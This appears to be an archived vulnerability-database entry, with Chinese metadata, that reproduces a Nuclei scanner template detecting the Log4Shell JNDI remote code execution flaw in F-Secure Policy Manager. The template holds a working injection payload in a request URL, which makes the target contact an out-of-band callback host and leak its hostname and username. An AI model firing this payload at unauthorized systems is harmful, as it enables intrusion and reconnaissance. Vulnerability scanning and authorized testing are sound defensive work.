---
title: 'f-secure-policymanager-log4j-rce: F-Secure Policy Manager - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: apache
product: F-Secure Policy Manager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/f-secure-policymanager-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/1ryy_9MeSUNUd0Px3GMf_94aYvkaXLm_px7pcM5qY5ypA8dkCdtUzZdWhtwGQU37sUKYDN63GF8o09zOwUNp1iTy9YvKO3VY5glfwGBj8koeTzFc4Vu9H8wy3SGKdRHLxb1JCW8rmzpGemo
references:
- https://s4e.io/tools/f-secure-policy-manager-remote-code-execution
- https://github.com/authomize/log4j-log4shell-affected/blob/main/affected_apps.md
- https://community.withsecure.com/en/kb/articles/9226-the-log4j-vulnerabilities-cve-2021-44228-cve-2021-45046-which-f-secure-products-are-affected-what-it-means-what-steps-should-you-take
- https://cve.imfht.com/poc_detail/43a2835d7c85358a4b2640790361fdad99cb7eac?lang=en
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/f-secure-policymanager-log4j-rce.yaml
- https://status.f-secure.com/incidents/sk8vmr0h34pd
---

# f-secure-policymanager-log4j-rce: F-Secure Policy Manager - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1ryy_9MeSUNUd0Px3GMf_94aYvkaXLm_px7pcM5qY5ypA8dkCdtUzZdWhtwGQU37sUKYDN63GF8o09zOwUNp1iTy9YvKO3VY5glfwGBj8koeTzFc4Vu9H8wy3SGKdRHLxb1JCW8rmzpGemo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：F-Secure Policy Manager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

F-Secure Policy Manager is susceptible to Log4j JNDI remote code execution.

## PoC

```yaml
id: f-secure-policymanager-log4j-rce

info:
  name: F-Secure Policy Manager - Remote Code Execution (Apache Log4j)
  author: shaikhyaser
  severity: critical
  description: |
    F-Secure Policy Manager is susceptible to Log4j JNDI remote code execution.
  reference:
    - https://discuss.elastic.co/t/apache-log4j2-remote-code-execution-rce-vulnerability-cve-2021-44228-esa-2021-31/291476
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"F-Secure Policy Manager"
  tags: cve,cve2021,rce,jndi,log4j,fsecure,oast,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'
  str: "{{rand_base(5)}}"

http:
  - raw:
      - |
        GET /fsms/fsmsh.dll?FSMSCommand=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/{{str}}} HTTP/1.1
        Host: {{Hostname}}
        Referrer: {{RootURL}}

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 490a00463044022055fb92fff323da0d79f3ab3247690b2dbc59391106593e19632ee8e5000e3cde02204b90b0b4ec5789033f95011f3bdb886769c67cdf60f079fa6a2460c929894119:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_f-secure-policymanager-log4j-rce-f-secure-policy-manager-remote-code-execution-apache-log4.yaml`](../../pocs/2025/2025_f-secure-policymanager-log4j-rce-f-secure-policy-manager-remote-code-execution-apache-log4.yaml)


## 参考链接

- https://s4e.io/tools/f-secure-policy-manager-remote-code-execution
- https://github.com/authomize/log4j-log4shell-affected/blob/main/affected_apps.md
- https://community.withsecure.com/en/kb/articles/9226-the-log4j-vulnerabilities-cve-2021-44228-cve-2021-45046-which-f-secure-products-are-affected-what-it-means-what-steps-should-you-take
- https://cve.imfht.com/poc_detail/43a2835d7c85358a4b2640790361fdad99cb7eac?lang=en
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/f-secure-policymanager-log4j-rce.yaml
- https://status.f-secure.com/incidents/sk8vmr0h34pd
